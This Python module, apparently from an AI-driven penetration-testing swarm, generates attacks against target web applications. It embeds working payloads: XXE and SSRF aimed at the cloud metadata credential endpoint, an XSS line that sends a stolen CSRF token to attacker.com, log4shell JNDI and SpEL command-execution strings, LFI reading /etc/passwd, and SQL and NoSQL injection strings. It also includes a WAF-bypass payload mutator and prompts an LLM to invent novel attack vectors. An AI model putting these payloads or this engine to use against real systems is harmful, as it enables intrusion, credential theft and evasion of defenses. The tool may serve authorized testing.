"""
CreativityEngine v100 — Novel attack generation beyond standard playbooks.

Standard scanners and even LLM agents tend to repeat the same well-known
attack patterns.  This module generates:
  1. Novel attack vectors not present in any known playbook
  2. Technique combinations (A+B → something neither achieves alone)
  3. WAF-bypassing payload mutations
  4. Tech-stack-specific vulnerability hypotheses
  5. Lateral thinking prompts — "what would a senior pentester try next
     that a scanner would completely miss?"

The engine has two modes:
  - CIPHER mode: calls the Cipher LLM sidecar for creative reasoning (when available)
  - Rule mode: uses hard-coded knowledge trees when LLM is unavailable

Both modes record novelty scores so the agent prioritises never-before-tried
approaches (integrates with NoveltyScorer if present).

CORTEX curiosity integration: the engine emits exploration incentive signals
via Redis when it generates truly novel attacks, encouraging the swarm to
continue investigating that attack surface.
"""
from __future__ import annotations

import json
import logging
import os
import random
import time
from dataclasses import dataclass, field
from typing import Any, Dict, List, Optional, Tuple

import httpx

logger = logging.getLogger(__name__)

_CIPHER_URL     = os.getenv("CIPHER_SIDECAR_URL", "http://localhost:8083")
_CIPHER_TIMEOUT = float(os.getenv("CREATIVITY_CIPHER_TIMEOUT", "15.0"))
_CIPHER_MODEL   = os.getenv("CIPHER_MODEL", "vext/cipher-32b")
_REDIS_TTL_S    = 3600
_REDIS_POOL     = None  # module-level ConnectionPool singleton


# ---------------------------------------------------------------------------
# Attack combination knowledge base
# ---------------------------------------------------------------------------

# Each entry: (technique_a, technique_b) → combined attack description + payloads
_COMBO_KNOWLEDGE: Dict[Tuple[str, str], Dict[str, Any]] = {
    ("ssrf", "xxe"): {
        "name": "XXE-to-SSRF",
        "description": "Use XXE parameter entities to trigger SSRF to internal services",
        "payloads": [
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><foo>&xxe;</foo>',
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://127.0.0.1:6379/info">]><foo>&xxe;</foo>',
        ],
        "novel_score": 0.7,
    },
    ("open_redirect", "ssrf"): {
        "name": "Redirect-to-SSRF",
        "description": "Chain open redirect to bypass SSRF allowlists",
        "payloads": [
            "https://legitimate.example.com@169.254.169.254",
            "https://169.254.169.254.legitimate.example.com",
        ],
        "novel_score": 0.75,
    },
    ("sqli", "xss"): {
        "name": "Second-order SQLi+XSS",
        "description": "Inject XSS payload via SQLi into stored data, triggers on render",
        "payloads": [
            "'; INSERT INTO users(name) VALUES('<script>alert(document.cookie)</script>'); --",
        ],
        "novel_score": 0.8,
    },
    ("jwt", "ssrf"): {
        "name": "JWT JKU SSRF",
        "description": "Point JWT jku/x5u to internal metadata service",
        "payloads": [
            '{"alg":"RS256","jku":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}',
        ],
        "novel_score": 0.85,
    },
    ("csrf", "xss"): {
        "name": "XSS-to-CSRF-Token-Theft",
        "description": "Use XSS to steal CSRF token and perform state-changing request",
        "payloads": [
            "<script>fetch('/api/csrf-token').then(r=>r.text()).then(t=>fetch('//attacker.com/?t='+t))</script>",
        ],
        "novel_score": 0.7,
    },
    ("path_traversal", "template_injection"): {
        "name": "Path+SSTI Chain",
        "description": "Traverse to a template file, inject SSTI via file include",
        "payloads": [
            "../../views/index.tpl?content={{7*7}}",
            "../../../../templates/base.html?title={{config.__class__.__mro__}}",
        ],
        "novel_score": 0.8,
    },
    ("deserialization", "ssrf"): {
        "name": "Deserialization-to-SSRF",
        "description": "Craft deserialization payload that triggers an outbound HTTP request",
        "payloads": [
            "rO0ABXQABAAASHRQUCB...",  # placeholder gadget chain
        ],
        "novel_score": 0.9,
    },
    ("oauth", "csrf"): {
        "name": "OAuth-state-CSRF",
        "description": "Missing state parameter in OAuth allows CSRF token fixation",
        "payloads": [
            "/oauth/authorize?client_id=legit&redirect_uri=https://attacker.com&state=",
        ],
        "novel_score": 0.65,
    },
}

# Tech-stack vulnerability hypotheses
# key: (language, framework, version_signal) → list of likely vulns
_TECH_HYPOTHESES: Dict[str, List[Dict[str, Any]]] = {
    "django": [
        {"vuln": "debug_mode", "check": "DEBUG=True in response", "severity": "high",
         "test": "/__debug__/ or /api/?format=api returns debug toolbar"},
        {"vuln": "template_injection", "check": "Django template engine", "severity": "high",
         "test": "{{7*7}} in user-controlled template field"},
        {"vuln": "pickle_deserialization", "check": "Django cache backend", "severity": "critical",
         "test": "Craft malicious pickle payload in session cookie"},
        {"vuln": "mass_assignment", "check": "Django REST Framework", "severity": "medium",
         "test": "Send extra fields in POST — DRF may bind them to model"},
    ],
    "laravel": [
        {"vuln": "debug_mode", "check": "APP_DEBUG=true", "severity": "high",
         "test": "Trigger 500 error — check for full stack trace disclosure"},
        {"vuln": "mass_assignment", "check": "Eloquent ORM", "severity": "medium",
         "test": "POST with extra fields to see if they are persisted"},
        {"vuln": "php_deserialization", "check": "Laravel serialized cookies", "severity": "critical",
         "test": "Modify base64-encoded session cookie with PHPGGC gadget chain"},
        {"vuln": "open_redirect", "check": "intended() redirect", "severity": "medium",
         "test": "/login?redirect=//evil.com"},
    ],
    "spring": [
        {"vuln": "log4shell", "check": "log4j in classpath", "severity": "critical",
         "test": "${jndi:ldap://oob.example.com/a} in User-Agent / X-Api-Version"},
        {"vuln": "actuator_exposure", "check": "/actuator endpoint", "severity": "high",
         "test": "GET /actuator/env, /actuator/mappings, /actuator/beans"},
        {"vuln": "spel_injection", "check": "Spring Expression Language", "severity": "critical",
         "test": "${T(java.lang.Runtime).getRuntime().exec('id')}"},
    ],
    "wordpress": [
        {"vuln": "xml_rpc", "check": "/xmlrpc.php accessible", "severity": "medium",
         "test": "Brute force via system.multicall amplification"},
        {"vuln": "user_enumeration", "check": "/?author=1 redirect", "severity": "low",
         "test": "Enumerate usernames via author ID redirect"},
        {"vuln": "plugin_sqli", "check": "Vulnerable plugin", "severity": "high",
         "test": "Run wpscan --enumerate plugins,vulnerabilities"},
        {"vuln": "rest_api_disclosure", "check": "/wp-json/wp/v2/users", "severity": "low",
         "test": "Fetch user list without auth"},
    ],
    "rails": [
        {"vuln": "mass_assignment", "check": "Strong parameters misconfigured", "severity": "high",
         "test": "POST with role=admin or is_admin=true"},
        {"vuln": "yaml_deserialization", "check": "YAML.load usage", "severity": "critical",
         "test": "Send crafted YAML payload in request body"},
        {"vuln": "erb_injection", "check": "ERB templates", "severity": "high",
         "test": "<%= 7*7 %> in user-controlled template field"},
    ],
    "node_express": [
        {"vuln": "prototype_pollution", "check": "Express + lodash/merge", "severity": "high",
         "test": '{"__proto__":{"admin":true}} in JSON body'},
        {"vuln": "regex_dos", "check": "Vulnerable regex in routing", "severity": "medium",
         "test": "Send excessively long input matching ReDoS-vulnerable patterns"},
        {"vuln": "nosql_injection", "check": "MongoDB + Express", "severity": "high",
         "test": '{"$gt":"", "password":{"$regex":".*"}} in login payload'},
    ],
    "php_generic": [
        {"vuln": "lfi", "check": "include/require with user input", "severity": "high",
         "test": "?file=../../../../etc/passwd%00"},
        {"vuln": "php_wrapper", "check": "stream wrapper misconfiguration", "severity": "critical",
         "test": "?file=php://filter/convert.base64-encode/resource=index.php"},
        {"vuln": "type_juggling", "check": "Loose comparisons (==)", "severity": "high",
         "test": 'Login with {"password":"0"} when hash starts with 0e'},
    ],
}

# WAF bypass mutation strategies
_MUTATION_STRATEGIES: Dict[str, List[str]] = {
    "html_encode":   ["&lt;", "&gt;", "&amp;", "&#60;", "&#62;"],
    "url_encode":    ["%3c", "%3e", "%22", "%27", "%2f"],
    "double_encode": ["%253c", "%253e", "%2522"],
    "unicode":       ["\\u003c", "\\u003e", "\\u0022", "\\u0027"],
    "case_mix":      ["ScRiPt", "iMg", "OnMoUsEoVeR"],
    "comment_break": ["/**/", "/*!*/", "/* comment */"],
    "null_byte":     ["%00", "\x00", "\\x00"],
    "whitespace":    ["\t", "\n", "\r", "+", "%09", "%0a", "%0d"],
}


# ---------------------------------------------------------------------------
# CreativityEngine
# ---------------------------------------------------------------------------

@dataclass
class NovelAttack:
    name: str
    description: str
    payloads: List[str]
    techniques: List[str]
    novelty_score: float
    confidence: float
    rationale: str = ""
    source: str = "rules"  # "rules" or "cipher"


class CreativityEngine:
    """
    Generate novel attack vectors and creative exploitation strategies.

    Falls back to rule-based generation when CIPHER is unavailable.
    Integrates with CORTEX curiosity module via Redis signals.
    """

    def __init__(
        self,
        run_id: str = "",
        agent_id: str = "",
        redis_url: str = "",
        novelty_scorer=None,   # optional NoveltyScorer instance
    ):
        self._run_id = run_id
        self._agent_id = agent_id
        self._redis_url = redis_url or os.getenv("REDIS_URL", "")
        self._novelty_scorer = novelty_scorer
        self._redis = None
        self._tried_attacks: set = set()

    # ------------------------------------------------------------------
    # Public API
    # ------------------------------------------------------------------

    async def generate_novel_attack(
        self,
        target_profile: Dict[str, Any],
        failed_attempts: List[Dict[str, Any]],
    ) -> List[NovelAttack]:
        """
        Generate attack vectors not present in standard playbooks.
        Tries CIPHER first, falls back to rule-based.
        """
        # Try CIPHER sidecar
        cipher_attacks = await self._cipher_novel_attack(target_profile, failed_attempts)
        if cipher_attacks:
            return cipher_attacks

        # Rule-based fallback
        return self._rule_novel_attacks(target_profile, failed_attempts)

    def combine_techniques(
        self,
        technique_a: str,
        technique_b: str,
    ) -> Optional[NovelAttack]:
        """
        Chain two techniques into a novel combined attack.
        Returns None if no combination is known.
        """
        key_ab = (technique_a.lower(), technique_b.lower())
        key_ba = (technique_b.lower(), technique_a.lower())

        combo = _COMBO_KNOWLEDGE.get(key_ab) or _COMBO_KNOWLEDGE.get(key_ba)
        if combo is None:
            # Try partial key match
            for (a, b), c in _COMBO_KNOWLEDGE.items():
                if technique_a.lower() in a or technique_a.lower() in b:
                    if technique_b.lower() in a or technique_b.lower() in b:
                        combo = c
                        break

        if combo is None:
            return None

        return NovelAttack(
            name=combo["name"],
            description=combo["description"],
            payloads=combo["payloads"],
            techniques=[technique_a, technique_b],
            novelty_score=combo.get("novel_score", 0.7),
            confidence=0.5,
            rationale=f"Known chaining technique: {technique_a} + {technique_b}",
            source="rules",
        )

    def mutate_payload(
        self,
        blocked_payload: str,
        waf_type: str,
        count: int = 10,
    ) -> List[str]:
        """
        Generate mutated versions of a blocked payload to bypass WAF.
        Returns up to `count` candidate payloads.
        """
        mutations = set()
        strategies = list(_MUTATION_STRATEGIES.values())
        random.shuffle(strategies)

        for strategy in strategies:
            for replacement in strategy:
                # Apply mutation to common attack chars
                for char in ["<", ">", "'", '"', "/", " "]:
                    if char in blocked_payload:
                        mutated = blocked_payload.replace(char, replacement, 1)
                        mutations.add(mutated)
                    if len(mutations) >= count:
                        return list(mutations)

        # Double-encode pass
        try:
            import urllib.parse as up
            mutations.add(up.quote(up.quote(blocked_payload)))
        except Exception:
            pass

        # Case randomization for HTML tags
        def random_case(s: str) -> str:
            return "".join(c.upper() if random.random() > 0.5 else c.lower() for c in s)

        if "<" in blocked_payload:
            mutations.add(random_case(blocked_payload))

        return list(mutations)[:count]

    def hypothesize_vulns(
        self,
        target_profile: Dict[str, Any],
    ) -> List[Dict[str, Any]]:
        """
        Based on tech stack, hypothesize which vulnerabilities SHOULD be present.
        Returns ordered list of hypotheses (highest impact first).
        """
        framework = (target_profile.get("framework") or "").lower()
        language  = (target_profile.get("language")  or "").lower()
        cms       = (target_profile.get("cms")        or "").lower()

        hypotheses: List[Dict[str, Any]] = []

        # Match against knowledge base
        for key, vuln_list in _TECH_HYPOTHESES.items():
            if (key in framework or key in language or key in cms or
                    framework in key or language in key or cms in key):
                hypotheses.extend(vuln_list)

        # Generic hypotheses based on API type
        api_type = (target_profile.get("api_type") or "").lower()
        if api_type == "graphql":
            hypotheses.extend([
                {"vuln": "graphql_introspection", "severity": "medium",
                 "test": "POST {__schema{types{name}}} — check if introspection enabled"},
                {"vuln": "graphql_sqli", "severity": "high",
                 "test": "Inject SQL in GraphQL variables"},
                {"vuln": "graphql_dos", "severity": "medium",
                 "test": "Deeply nested query to exhaust server resources"},
            ])
        if api_type in ("rest", "graphql"):
            hypotheses.extend([
                {"vuln": "broken_object_level_auth", "severity": "high",
                 "test": "Change object IDs in requests to access other users' data"},
                {"vuln": "mass_assignment", "severity": "medium",
                 "test": "Add extra fields to POST/PATCH requests"},
            ])

        # Sort by severity
        sev_rank = {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4}
        hypotheses.sort(key=lambda h: sev_rank.get(h.get("severity", "info"), 4))

        return hypotheses

    def lateral_think(
        self,
        current_context: Dict[str, Any],
    ) -> List[str]:
        """
        Generate 'what would a senior pentester try next' suggestions.
        Returns list of action strings.
        """
        suggestions = []
        findings_so_far = current_context.get("findings", [])
        failed_tools = current_context.get("failed_tools", [])
        current_phase = current_context.get("phase", "")
        target_profile = current_context.get("target_profile", {})

        # If we found an SSRF, try to chain to RCE
        if any("ssrf" in str(f).lower() for f in findings_so_far):
            suggestions.append(
                "SSRF found — try pivoting to internal Redis (dict://127.0.0.1:6379/) "
                "or IMDS credential theft"
            )

        # If sqlmap failed, try manual blind injection
        if "inject.sqlmap" in failed_tools:
            suggestions.append(
                "sqlmap failed — try manual time-based blind SQLi with: "
                "1' AND SLEEP(5)-- or 1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--"
            )

        # If nuclei found nothing, try manual CVE probing for detected versions
        versions = current_context.get("detected_versions", {})
        for component, version in versions.items():
            suggestions.append(
                f"Check CVE database for {component} {version} — nuclei may not have current templates"
            )

        # Error page analysis
        if target_profile.get("error_disclosures"):
            suggestions.append(
                "Error disclosures found — extract internal paths from stack traces "
                "and probe those paths directly for additional exposure"
            )

        # If WAF is present but bypass hasn't been tried
        waf = target_profile.get("waf", "")
        if waf and "bypass" not in str(current_context.get("tried_chains", [])):
            suggestions.append(
                f"WAF detected ({waf}) but bypass chain not attempted — "
                f"try: sqlmap --tamper=space2comment,between,randomcase with --technique=T"
            )

        # GraphQL-specific
        if target_profile.get("has_graphql"):
            suggestions.append(
                "GraphQL found — try batch query amplification, introspection, "
                "and __typename injection for schema disclosure"
            )

        # General lateral thinking prompts if no specific context
        if not suggestions:
            suggestions.extend([
                "Check for HTTP request smuggling — CL.TE or TE.CL desync on the load balancer",
                "Try parameter pollution: duplicate params (?id=1&id=2) to confuse WAF vs backend",
                "Look for second-order injection: inject payload that triggers on data retrieval",
                "Test for host header injection: X-Forwarded-Host, X-Host, Forwarded headers",
                "Check for web cache poisoning via unkeyed headers",
            ])

        return suggestions[:5]  # Return top 5 suggestions

    async def emit_curiosity_signal(
        self,
        attack: NovelAttack,
        target: str,
    ) -> None:
        """
        Emit a curiosity exploration incentive to CORTEX via Redis.
        High-novelty attacks signal the swarm to explore this surface more.
        """
        if attack.novelty_score < 0.7:
            return  # Only emit for genuinely novel attacks
        r = self._get_redis()
        if r is None:
            return
        try:
            stream_key = f"cortex_curiosity:{self._run_id}"
            r.xadd(stream_key, {
                "agent_id":     self._agent_id,
                "attack_name":  attack.name,
                "target":       target,
                "novelty":      str(attack.novelty_score),
                "techniques":   ",".join(attack.techniques),
                "ts":           str(time.time()),
            })
            r.expire(stream_key, _REDIS_TTL_S)
        except Exception as exc:
            logger.debug("[creativity] curiosity signal error: %s", exc)

    # ------------------------------------------------------------------
    # CIPHER integration
    # ------------------------------------------------------------------

    async def _cipher_novel_attack(
        self,
        target_profile: Dict[str, Any],
        failed_attempts: List[Dict[str, Any]],
    ) -> List[NovelAttack]:
        """Call Cipher LLM sidecar for creative attack generation."""
        prompt = self._build_cipher_prompt(target_profile, failed_attempts)
        try:
            async with httpx.AsyncClient(timeout=_CIPHER_TIMEOUT) as client:
                resp = await client.post(
                    f"{_CIPHER_URL}/v1/chat/completions",
                    json={
                        "model":       _CIPHER_MODEL,
                        "messages": [
                            {
                                "role": "system",
                                "content": (
                                    "You are an expert penetration tester specializing in "
                                    "creative, novel attack vectors that automated scanners miss. "
                                    "Always respond with a JSON array."
                                ),
                            },
                            {"role": "user", "content": prompt},
                        ],
                        "max_tokens":  1024,
                        "temperature": 0.7,
                    },
                )
                if resp.status_code != 200:
                    return []
                data = resp.json()
                text = data.get("choices", [{}])[0].get("message", {}).get("content", "")
                return self._parse_cipher_attacks(text)
        except Exception as exc:
            logger.debug("[creativity] CIPHER unavailable: %s", exc)
            return []

    def _build_cipher_prompt(
        self,
        target_profile: Dict[str, Any],
        failed_attempts: List[Dict[str, Any]],
    ) -> str:
        tech = json.dumps(target_profile, default=str)[:800]
        failed = json.dumps([a.get("technique", "") for a in failed_attempts[:10]])
        return (
            f"You are an expert penetration tester. Given this target:\n{tech}\n\n"
            f"These techniques have already been tried and failed:\n{failed}\n\n"
            f"Generate 3 creative, novel attack vectors that a scanner would miss. "
            f"For each, provide: name, description, specific payload, "
            f"and novelty_score (0.0-1.0). Format as JSON array."
        )

    def _parse_cipher_attacks(self, text: str) -> List[NovelAttack]:
        import re
        json_match = re.search(r"\[.*\]", text, re.DOTALL)
        if not json_match:
            return []
        try:
            items = json.loads(json_match.group())
            attacks = []
            for item in items:
                attacks.append(NovelAttack(
                    name=item.get("name", "cipher_attack"),
                    description=item.get("description", ""),
                    payloads=[item.get("payload", "")],
                    techniques=item.get("techniques", []),
                    novelty_score=float(item.get("novelty_score", 0.7)),
                    confidence=0.5,
                    rationale=item.get("rationale", ""),
                    source="cipher",
                ))
            return attacks
        except Exception:
            return []

    # ------------------------------------------------------------------
    # Rule-based fallback
    # ------------------------------------------------------------------

    def _rule_novel_attacks(
        self,
        target_profile: Dict[str, Any],
        failed_attempts: List[Dict[str, Any]],
    ) -> List[NovelAttack]:
        """Generate novel attacks from rule base when CIPHER is unavailable."""
        failed_techs = {a.get("technique", "").lower() for a in failed_attempts}
        attacks = []

        # Technique combinations not yet tried
        for (ta, tb), combo in _COMBO_KNOWLEDGE.items():
            if ta not in failed_techs and tb not in failed_techs:
                attack = self.combine_techniques(ta, tb)
                if attack and attack.name not in self._tried_attacks:
                    attacks.append(attack)
                    self._tried_attacks.add(attack.name)

        # Tech-stack hypotheses as attacks
        for hyp in self.hypothesize_vulns(target_profile):
            if hyp.get("test"):
                attack = NovelAttack(
                    name=hyp["vuln"],
                    description=hyp.get("check", ""),
                    payloads=[hyp["test"]],
                    techniques=[hyp["vuln"]],
                    novelty_score=0.6,
                    confidence=0.4,
                    rationale=f"Tech-stack hypothesis: {target_profile.get('framework', 'unknown')}",
                    source="rules",
                )
                if attack.name not in self._tried_attacks:
                    attacks.append(attack)
                    self._tried_attacks.add(attack.name)

        # Sort by novelty score descending, return top 5
        attacks.sort(key=lambda a: a.novelty_score, reverse=True)
        return attacks[:5]

    # ------------------------------------------------------------------
    # Redis
    # ------------------------------------------------------------------

    def _get_redis(self):
        if self._redis is not None:
            return self._redis
        if not self._redis_url:
            return None
        try:
            global _REDIS_POOL
            from redis import ConnectionPool, Redis
            if _REDIS_POOL is None:
                _REDIS_POOL = ConnectionPool.from_url(
                    self._redis_url, decode_responses=True, max_connections=4,
                )
            self._redis = Redis(connection_pool=_REDIS_POOL)
        except Exception as exc:
            logger.debug("[creativity] Redis unavailable: %s", exc)
        return self._redis
